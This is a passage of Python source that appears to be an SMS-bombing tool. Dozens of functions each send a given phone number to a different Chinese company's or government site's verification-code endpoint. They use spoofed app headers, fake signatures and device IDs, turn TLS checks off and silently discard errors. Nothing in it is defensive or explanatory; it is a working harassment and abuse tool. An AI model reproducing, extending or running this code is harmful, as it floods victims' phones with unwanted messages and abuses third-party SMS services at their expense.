    headers = {'User-Agent': 'okhttp/4.2.2', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'traceId': '17822692401450200760615400000000000000000000000000000000', 'Authorization': '', 'ip': '192.168.10.113', 'FrontType': 'egc-mobile-ui', 'terminalType': 'android', 'terminalVersion': '2.12.12', 'phoneType': 'PJE110', 'osVersion': '16', 'channel': 'cdt', 'deviceNo': 'baf4076bad378b720f8313f3306c5132', 'Content-Type': 'application/json; charset=UTF-8', 'Cache-Control': 'no-cache'}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_072_iot_app_supor(phone):
    url = 'https://iot-app.supor.com/iot/app/v1/user/sendSmsCode'
    payload = {'areaCode': '+86', 'mobile': phone}
    headers = {'User-Agent': 'okhttp/3.14.9', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'token-header': 'Authorization', 'Authorization': 'Bearer', 'uniqueId': 'ANDROID-ffffffff-ab86-9c00-ffff-ffffab869c00', 'appVersion': '3.6.2', 'source': 'ANDROID', 'lat': '', 'lon': '', 'Content-Type': 'application/json; charset=UTF-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_073_appapi_lvcchong(phone):
    url = 'https://appapi.lvcchong.com/appBaseApi/codeVerifySendRegisterSms'
    params = {'channelMessage': 'LVCC-A-PH_2.8.1_OPPO-A6'}
    data = {'mobile': phone, 'ownerId': '0'}
    headers = {'User-Agent': 'okhttp/4.9.3', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'token': '', 'device_type': 'PJE110', 'device_id': '', 'device_mac': '', 'device_os': 'Android16', 'device_name': 'kalama', 'device_os_version': '16', 'app_version': '2.8.1', 'channel_name': 'prodOppo'}
    try:
        return requests.post(url, params=params, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_074_cxjapp_chexiang(phone):
    url = 'https://cxjapp.chexiang.com/service/app/user/getSmsCode'
    payload = {'accountName': phone, 'useType': 3, 'appCode': 'MongoToC', 'accountType': '2'}
    headers = {'User-Agent': '{"appCode":"MongoToC","appVersion":"9.1.6","clientId":"188957061e2847379d63f33c87b77bd5","deviceId":"ffffffff-eedc-d96b-0000-00005d7efd3d","deviceManufacturer":"OnePlus","origin":"Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36","plateformType":"android","signVersion":"0.2","signature":"","sourceCode":"CXB0017","userToken":""}', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Content-Type': 'application/json', 'sec-ch-ua-platform': '"Android"', 'saikemobilehead': '{"deviceId":"ffffffff-eedc-d96b-0000-00005d7efd3d","appVersion":"9.1.6","plateformType":"android","clientId":"188957061e2847379d63f33c87b77bd5","sourceCode":"CXB0017","appCode":"MongoToC","deviceManufacturer":"OnePlus","userToken":""}', 'sec-ch-ua': '"Not)A;Brand";v="8", "Chromium";v="138", "Android WebView";v="138"', 'sec-ch-ua-mobile': '?1', 'Origin': 'https://cxjapp.chexiang.com', 'X-Requested-With': 'com.saike.android.mongo', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://cxjapp.chexiang.com/cx/cxj/web/pages/login/mslogin?backUrl=%2Fpages%2Fmember%2Findex', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'user_trace_cookie=CiA9E2o7YyOSRBPRxl7rAg==; sl-session=9dfiH6O0PGrTanV2ZAXw/Q==; scookie0=4f50b52591354591bd44352885316c05; scookie1=1782276900498; cxjapp_platform_data=%7B%22uuid%22%3A%224AC7A652-6614-4D0E-94A6-2430B3BBD580%22%2C%22version%22%3A%22H5_6.7.5%22%2C%22cityName%22%3A%22%u4E0A%u6D77%u5E02%22%2C%22cityCode%22%3A%22310100%22%2C%22userId%22%3A%22%22%2C%22mobile%22%3A%22%22%7D; scookie2=1782276900938'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_075_12345_linyi(phone):
    url = 'https://12345.linyi.gov.cn/gov/app-auth/member/phonecode'
    params = {'e': '1'}
    payload = {'phone': phone}
    headers = {'User-Agent': 'null chuangqi.o.409.cn.gov.linyi12345/1.1.83', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'version': '1.1.83', 'orgid': '409', 'platform': 'android', 'imei': '', 'CQ-AGENT': '{"os":"android","imei":"028cb2191e6019a1","osversion":"16","network":"wifi","version":"1.1.83","core":"2.2.1"}', 'cq-token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Cookie': 'orgid=409; redirectToken=79a64988c55140e1b58d12d5591200fa-177253471; redirect='}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_076_customer_yueyequan(phone):
    url = 'https://customer.yueyequan.cn/comu-mem/v1/account/sec/account/phoneReg/sendSms'
    payload = {'mobile': phone, 'nation': '86', 'nationcode': '86', 'phone': phone}
    headers = {'User-Agent': 'okhttp/4.2.0 (Android 16; OnePlus PJE110 Build/U.33c6f5d-1187a86-1187a84 4.1.4 41040 release baic-orv-app-android baicorvApp baic-orv-app-android)', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'identity', 'br_interactive_uuid': '2999d972-e102-4bfd-bc25-e92d563cf1d6', 'buildVersion': '41040', 'appInfo': '{"appVersion":"4.1.4","osVersion":"Android 16","appType":"Android","deviceId":"1527bc0be8bc47a8c59cd95ecee2a8cc@1782048905999","deviceName":"OnePlus PJE110"}', 'appTheme': 'AQUA', 'Cache-Control': 'no-cache', 'userid': '', 'ice-auth-appkey': '78508a5a04494c3baf1667a5a9b82acd', 'ice-auth-sign': 'b9c04b9e3cb989cd460f4f77e28039d187c69b7a293d29d4b9bbad0fdb93a3f70a3b06d4dee5c0c9abbd6483aafeebcb', 'ice-auth-timestamp': '1782384198661', 'Content-Type': 'application/json;charset=UTF-8', 'Cookie': ';;;;'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_077_xyl_xinyunla(phone):
    url = 'https://xyl.xinyunla.com/prod-api/api/v1/sendCode'
    headers = {'Content-Type': 'application/json; charset=utf-8', 'Host': 'xyl.xinyunla.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.10.0'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_078_xjylbz(phone):
    url = 'https://app.xjylbz.cn/hsa-pss-appservice/app/forward/acct/appSendRegSms'
    headers = {'Content-Type': 'application/json'}
    payload = {'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_079_as_hypergryph(phone):
    url = 'https://as.hypergryph.com/general/v1/send_phone_code'
    headers = {'Content-Type': 'application/json'}
    payload = {'phone': phone, 'type': 2}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_080_starrypro_lastsurvivor(phone):
    url = 'https://starrypro.lastsurvivor.cn/starry/fetchVerifyCode'
    headers = {'Content-Type': 'application/x-www-form-urlencoded'}
    data = {'data': json.dumps({'mobile': phone})}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_081_47_108(phone):
    url = 'http://47.108.160.216:8080/generateCode'
    params = {'phone': phone}
    try:
        return requests.get(url, params=params, timeout=10, verify=False)
    except:
        pass

def ep_082_n_zy(phone):
    url = f'https://n.zy.16163.com/api/v1/phone-captchas/86-{phone}'
    try:
        return requests.post(url, timeout=10, verify=False)
    except:
        pass

def ep_083_wappass_baidu(phone):
    url = 'https://wappass.baidu.com/wp/api/login/sms'
    data = {'staticpage': 'https%3A%2F%2Ficash.baidu.com%2Fstatic%2Fhiloan%2Fapp%2Fstatic%2Flogin%2Fv3Jump.html', 'charset': 'UTF-8', 'tpl': 'fbuym', 'apiver': 'v3', 'tt': '1523953619675', 'username': phone, 'dialogVerifyCode': '', 'vcodesign': '', 'vcodestr': '', 'countrycode': '', 'ctype': '', 'dv': 'tk0.44914422713025791523953610678%40gge0lq7k3YtmzBBH76D4aItHaIsGa1NGzXsOHVAk0lp6hi76JYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0d769i76DYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0~tkLi760YtmzBBH76D4aItHaIsGa1NGzXsOHVAk0PtxFi76KYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0'}
    try:
        return requests.post(url, data=data, timeout=10, verify=False)
    except:
        pass

def ep_084_formal_reset(phone):
    url = 'https://formal.reset.whole.v2.solveapple.cn/api/client/member/sendMsg'
    payload = {'companyCode': 'MM', 'phoneNum': phone}
    headers = {'User-Agent': 'okhttp/4.11.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'companyCode': 'MM', 'appPkgName': 'com.find.search.baby.location', 'appCode': 'SJDWSSXR', 'oaId': 'F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157', 'Authorization': '', 'appVersion': '1.3', 'platform': 'android', 'Content-Type': 'application/json; charset=UTF-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_085_chetuoche(phone):
    url = 'https://api.chetuoche.net/api/user/sendYzmV2'
    payload = {'user_type': 'customer', 'phone': phone, 'purpose': '2', 'smsType': '1'}
    headers = {'User-Agent': 'okhttp-okgo/jeasonlzy', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Accept-Language': 'zh-CN,zh;q=0.8', 'timestamp': '1782997720', 'sign': '0cee2a85a490572cc7cc34132a6ecd48', 'usertype': 'customer', 'appEntitySource': '101', 'orderPublishVersion': '2', 'Authorization': '', 'platform': 'android', 'version-name': '3.6.5', 'version-num': '351', 'platform-version-num': '16', 'phone-model': 'PJE110', 'environment': 'prd', 'channelSource': '101', 'appMarketSource': '4', 'appType': '1', 'device': '9ABE989F24753E5D7544640DD049103B36002C10', 'location': '39.90881,116.397411', 'Content-Type': 'application/json;charset=utf-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_086_animaltranslate_91smhappy(phone):
    url = 'http://animaltranslate.91smhappy.com/security/smsCode'
    params = {'mobile': phone}
    headers = {'User-Agent': 'okhttp/3.12.1', 'Connection': 'Keep-Alive', 'Accept': 'application/json', 'Accept-Encoding': 'gzip', 'content-type': 'application/json;charset=UTF-8', 'x-custom-p': 'com.zmw.maogou', 'x-custom-v': '2.6.0', 'x-custom-d': 'Android', 'x-custom-sv': '16', 'x-custom-c': 'oppo', 'x-custom-uid': '9609811a3f6cf3eb', 'token': '', 'x-custom-ua': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Cookie': ''}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_087_apponline_365lawhelp(phone):
    url = 'https://apponline.365lawhelp.com/index.php/common/sendSms'
    data = {'phone': phone, 'type': 'checkregister'}
    headers = {'User-Agent': 'okhttp/4.12.0', 'Accept-Encoding': 'gzip', 'version_number': '8.1.3', 'androidversion': '16', 'devicebrand': 'OnePlus:PJE110', 'edition': '8.1.3', 'system': 'android', 'source': 'oppo', 'sign': '05A98B7A50AB48B0C197555AF010334B', 'timestamp': '1782999068', 'Cookie': 'PHPSESSID=95bdc4103b97786ce9d617a5bf658fd2'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_088_appapi_hooply(phone):
    url = 'https://appapi.hooply.net/sms_code/send'
    data = {'phone': phone}
    headers = {'User-Agent': 'okhttp/3.12.13', 'Accept-Encoding': 'gzip', 'version': 'android-2.7.5', 'areacode': '86', 'language': 'zh', 'signhl': '542B9BEA5C0BC8F67EEED19FFDB55812', 'appidhl': '1861318651400372224', 'noncehl': 'b2ebe447dce44690b924a47e87ec2bcc', 'timestamphl': '1783048592968', 'versionhl': '1.0.0', 'Cookie': 'XSESSIONID=N2QzZGRjMTUtMDc3Mi00YzNhLWE1NDctOGY1MDUyM2IxMzE3'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_089_gxlns(phone):
    url = 'https://app.gxlns.cn/app_v1/message/sms/send/appLogin'
    data = {'phone': phone, 'oneClickErrType': '', 'oneClickErr': '', 'sourceType': 'login', 'equipmentId': '62f45488-f06c-42a7-8214-7a2d225682fb', 'deviceId': '62f45488-f06c-42a7-8214-7a2d225682fb', 'appVersion': '1.80.39', 'appType': 'android-app-user', 'osType': 'android', 'platform': 'android', 'deviceOs': 'android', 'mac': '0', 'oaid': 'F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157', 'idfa': '0', 'androidId': '0', 'systemVersion': '36', 'deviceModel': 'PJE110', 'deviceBrand': 'OnePlus', 'deviceOaid': 'F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157', 'deviceImei': '0', 'channel': 'android-oppo', 'marketName': 'android-oppo', 'runEnv': 'android'}
    headers = {'User-Agent': 'okhttp/4.2.1', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'token': ''}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_090_yjq(phone):
    url = 'https://api.yjq.com/main/app/anyms/account/v1/send-vfcode'
    headers = {'user-agent': 'Dart/3.11 (dart:io)', 'phone-brand': 'vivo', 'accept-encoding': 'gzip', 'device-id': '', 'content-type': 'application/json', 'source_channel': 'APP', 'os-name': 'android', 'phone-os-version': 'DPD2221_A_14.1.7.31.W10.V000L1', 'sign': '1234', 'accept': 'application/json, text/javascript', 'accept-language': 'zh-cn', 'host': 'api.yjq.com', 'vcode': '1.4.8', 'phone-model': 'iPA2375'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_091_jiuchao(phone):
    url = 'https://www.jiuchao.net:48080/app-api/member/auth/send-sms-code'
    headers = {'Accept': '*/*', 'terminal': '32', 'tenant-id': '1', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'www.jiuchao.net:48080', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'mobile': phone, 'scene': 1}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_092_douwu_beifan888(phone):
    url = 'http://douwu.beifan888.cn/api/user/captcha'
    headers = {'token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'douwu.beifan888.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.0'}
    payload = {'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_093_kuaiyazhineng(phone):
    url = f'https://api.kuaiyazhineng.com/app/index/sendCode?telphone={phone}&select_yzmlogin=2&version=3.5.1&platform=android'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'api.kuaiyazhineng.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.get(url, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_094_4s12580(phone):
    url = f'https://app.4s12580.com/znml/api/smsverify?sign=2C529487CFAA433DB60E47D596590F3E&model=3&sim={phone}'
    headers = {'Authorization': 'mapgoo.net2015', 'AppKey': '83B96FA6FB77CDEC7C76BB535D4BA733', 'APP-VERSION': 'a-7.0.5', 'Query': '&&0&1783520408', 'Sign': '431c737e6e39775c1e995c5e923b0a87', 'language': 'zh-CN', 'Timezone': '2026-07-08 22:20:08+08:00;;Asia/Shanghai', 'userID': '0', 'model': 'iPA2375', 'brand': 'vivo', 'sysVersion': '14', 'token': '', 'Host': 'app.4s12580.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.12.0'}
    try:
        return requests.get(url, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_095_iot_api_loncinindustries(phone):
    url = 'https://iot-api.loncinindustries.com/api/login/login-monile-verify'
    headers = {'Content-Language': 'zh_CN', 'Platform': 'ANDROID', 'Mansuoid': '', 'Blade-Auth': '', 'Version': '1.3.1', 'PhoneModel': 'vivo_iPA2375', 'Source': 'VOGE', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'iot-api.loncinindustries.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.3'}
    try:
        return requests.post(url, data=phone, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_096_admin_xiaohuangyachuxing(phone):
    url = 'https://admin.xiaohuangyachuxing.com/xhy-user-gateway/user/sendMsg'
    headers = {'Content-Type': 'application/json; charset=UTF-8', 'Host': 'admin.xiaohuangyachuxing.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.6', 'trackId': '084ceb8c-752e-47a4-b7ef-75a6e70b1062', 'fromApp': 'app', 'sign': 'fe2099bfb2ef65f6d03a7c8898cf3dde471ef8be56656e74e460f1980783effa', 'regionId': '-1', 'lat': '', 'lng': '', 'sessionId': '', 'version': '222', 'timestamp': '1783521388', 'loginDevice': 'iPA2375'}
    payload = {'messageType': '1', 'smsTypeEnum': 'SMS_TYPE_1', 'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_097_gateway_xsdwc(phone):
    url = 'http://gateway.app.xsdwc.cjmxt.cn/api/phone/checkcode'
    body = {'uid': 0, 'loginKey': '', 'osType': 0, 'version': 500, 'channel': 'vivo', 'imei': 'e0d5c7afcca665d2', 'appCode': 'wanshengyeshequ', 'customerId': 88}
    headers = {'headKey': json.dumps(body, separators=(',', ':')), 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'gateway.app.xsdwc.cjmxt.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.0'}
    payload = {'number': phone, 'code': '86', 'checkCodeType': '1', 'imei': 'e0d5c7afcca665d2'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_098_ingeniouseyes(phone):
    url = f'http://api.ingeniouseyes.com/ineyes-api/api/common/sendVerifyCode?phone={phone}'
    headers = {'Content-Type': 'application/json', 'token': '', 'device': 'Android_Cabinet', 'Accept-Language': 'zh_CN', 'Host': 'api.ingeniouseyes.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.14.9'}
    try:
        return requests.get(url, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_099_ztypappapi_taichangwang(phone):
    url = 'https://ztypappapi.taichangwang.cn/v1/account/send-sms'
    headers = {'X-Request-From': 'MobileApp', 'X-Request-Referer': 'wx3edd4ae2d7432758', 'NoEncryption': '1', 'osName': 'vivo', 'deviceBrand': 'vivo', 'User-Agent': 'uni-app-x/4.87', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'ztypappapi.taichangwang.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'type': 2, 'user_phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_100_magneton(phone):
    url = 'https://www.magneton.com/whitebeardoctor/api/v1/authentication/retrieveSMSCode'
    headers = {'Content-Type': 'application/json; charset=UTF-8', 'Host': 'www.magneton.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.12.0'}
    payload = {'countryCode': '86', 'mobileNumber': phone, 'device': {'appName': 'WhiteBearDoctor', 'appVersion': '2.8', 'countryCode': 'CN', 'currencyCode': 'CNY', 'deviceId': '100d8559081756db47d', 'deviceName': 'Vivo iPA2375', 'languageCode': 'zh', 'latitude': '', 'locationEnabled': 0, 'longitude': '', 'machineModel': 'iPA2375', 'manufacturer': 'vivo', 'notificationEnabled': 0, 'platform': 1, 'systemName': 'Android', 'systemVersion': '14', 'timeZoneInterval': 28800}, 'landerId': ''}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_101_engineer_fengxiu(phone):
    url = 'https://engineer.fengxiu.cn/engineer/message/sendMessage'
    headers = {'Content-Type': 'application/json;charset=utf-8', 'Host': 'engineer.fengxiu.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.9.1'}
    payload = {'username': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_102_apirmbprod_rongmeibao(phone):
    url = f'https://apirmbprod.rongmeibao.com/buyer_portal/buyer_user/get_verification_code?mobile={phone}'
    headers = {'Authorization': '', 'end-side': 'APP', 'login-device-id': 'ac6b2a7d00b6091317b8a8b52b113807', 'Content-Type': 'application/json', 'x-teamy-trace-id': '73bfcd86353085bd5dbde2c1d697c163', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'apirmbprod.rongmeibao.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.get(url, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_103_oqishang(phone):
    url = 'https://api.oqishang.com/v1/auth/sms'
    headers = {'X-Auth-Token': '', 'X-Client': 'android/2.12.2', 'Accept': 'application/json, text/plain,,image/webp, */*', 'X-Mid': 'dW5rbm93bg==', 'X-Info': 'eyJhcHBfdmVyc2lvbiI6IjIuMTIuMiIsImRldmljZV9tb2RlbCI6ImlQQTIzNzUiLCJkZXZpY2Vfb3MiOiJBbmRyb2lkIiwicmVzb2x1dGlvbiI6IjI4MDAqMTk2OCIsImRldmljZV9tYW51ZmFjdHVyZXIiOiJ2aXZvIiwibWFjIjoidW5rbm93biIsImNhcnJpZXIiOiLmnKrnn6UiLCJpbWVpIjoidW5rbm93biIsImRldmljZV9vc192ZXJzaW9uIjoiMTQiLCJjdXN0b21lcl9pZCI6Ii0xIiwibmV0d29ya190eXBlIjoiV2lGaSIsImFuZHJvaWRfaWQiOiJ1bmtub3duIiwib2FpZCI6Ijk3NTkzYjg0NDM3MGNlN2FkZjM5ODUxMjNjODFiODljMTIyNjI5YTdlNDQzZmY3MDcwMDg2NmY2NjI3OTM5MWQifQ==', 'X-Platform': 'vivo', 'Accept-Encoding': 'identity', 'X-Device-Id': 'ef3f206f-5646-4a06-a5fe-e4f4cf57219f', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'api.oqishang.com', 'Connection': 'Keep-Alive', 'User-Agent': 'okhttp/4.9.0'}
    payload = {'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_104_a_wdwlb(phone):
    url = 'https://a.wdwlb.com/api/sms/send'
    headers = {'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'Mozilla/5.0 (Linux; U; Android 14; zh-cn; iPA2375 Build/UP1A.231005.007) AppleWebKit/533.1 (KHTML, like Gecko) Version/5.0 Mobile Safari/533.1', 'x-wlb-timestamp': '1784093068061', 'x-wlb-sign': '13af7f65d7b7ead9c3fc4d18e8e4dee0', 'Content-Type': 'application/json;charset=utf-8', 'Host': 'a.wdwlb.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'data': {'appType': 2, 'mobilePhone': phone, 'type': 2, 'voice': not not False}, 'platType': '1'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_105_trial_pro_dsfabr(phone):
    url = 'https://trial-pro.dsfabr.cn/api/sms/getSmsCode'
    headers = {'User-Agent': 'Mozilla/5.0 (X11; Windows) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.5790.168 Safari/537.36 HeyTapBrowser/40.10.18.2', 'Content-Type': 'application/json', 'resultUrl': 'https://trial-pro.dsfabr.cn/103/home', 'X-Tenant-Id': '103', 'token': '', 'Origin': 'https://trial-pro.dsfabr.cn', 'Referer': 'https://trial-pro.dsfabr.cn/103/home', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Host': 'trial-pro.dsfabr.cn'}
    payload = {'mobile': phone, 'nationCode': '86'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_106_lwspay_luowice(phone):
    url = 'https://lwspay.luowice.cn/lws/wechatlogin/mobileSend'
    headers = {'user-agent': 'Dart/3.5 (dart:io)', 'content-type': 'application/json', 'accept-encoding': 'gzip', 'host': 'lwspay.luowice.cn'}
    payload = {'event': 'register', 'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_107_qipeizhitongche(phone):
    url = f'https://api.qipeizhitongche.com/ps/api/other/code?phone={phone}'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'api.qipeizhitongche.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.get(url, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_108_iyanan_yanan(phone):
    import time
    import random
    url = 'https://iyanan.yanan.gov.cn/user-app/send/sendSMSToMobile'

    def v2():
        return ''.join(random.choices('abcdef0123456789-', k=36))
    v = v2()
    headers = {'User-Agent': 'okhttp/4.2.2', 'Accept': 'application/json; charset=utf-8', 'deviceId': v, 'platform': 'android', 'platformVersion': '36', 'appVersion': '1.1.5', 'toonType': '227', 'X-Toon-User-Agent': f'platform:Android,deviceId:{v2()},appVersion:1.1.5,platformVersion:36,toonType:227', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'iyanan.yanan.gov.cn'}
    payload = {'appType': 'regist', 'countryCode': '0086', 'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_109_gateway_mymlsoft(phone):
    import time
    import random
    url = 'https://gateway.mymlsoft.com/gateway/user/api/newUserCenter/sendUserCenterCode'

    def v2(k):
        return ''.join(random.choices('abcdef0123456789', k=k))
    params = {'time': str(int(time.time() * 1000)), 'token': 'com.meiling.smartlife', 'sign': v2(32)}
    headers = {'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 16; PJE110 Build/TP1A.220905.001)', 'machineCode': v2(16) + 'PJE110', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'gateway.mymlsoft.com'}
    payload = {'phone': phone}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_110_interface_darenlaiye(phone):
    import time
    import random
    url = 'https://interface.darenlaiye.com/darenlaiyeApp/user/addNewValidateCodeV202401'
    v = ''.join(random.choices('abcdef0123456789', k=20))
    params = {'phone': phone, 'rid': v}
    headers = {'User-Agent': 'Dart/3.12 (dart:io)', 'Accept-Encoding': 'gzip', 'content-type': 'application/json; charset=utf-8', 'content-length': '0', 'Host': 'interface.darenlaiye.com'}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_111_a_wdwlb(phone):
    import time
    import random
    url = 'https://a.wdwlb.com/api/sms/send'
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; U; Android 16; zh-cn; PJE110 Build/TP1A.220905.001) AppleWebKit/533.1 (KHTML, like Gecko) Version/5.0 Mobile Safari/533.1', 'x-wlb-timestamp': str(int(time.time() * 1000)), 'x-wlb-sign': ''.join(random.choices('abcdef0123456789', k=31)), 'content-type': 'application/json;charset=utf-8', 'Host': 'a.wdwlb.com'}
    payload = {'data': {'appType': 0, 'mobilePhone': phone, 'type': 2, 'voice': not True}, 'platType': '1'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_112_hsfye(phone):
    url = 'https://api.hsfye.cn/api/login/send-sms-code'
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 (Immersed/40.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'YQ-App-Version-Code': '165', 'YQ-Platform': 'android', 'appid': 'wx51255f073', 'YQ-App-Id': 'wx51263', 'YQ-Token': '', 'platform': 'android', 'token': '', 'Host': 'api.hsfye.cn'}
    payload = {'mobile': phone, 'type': 1}
    try:
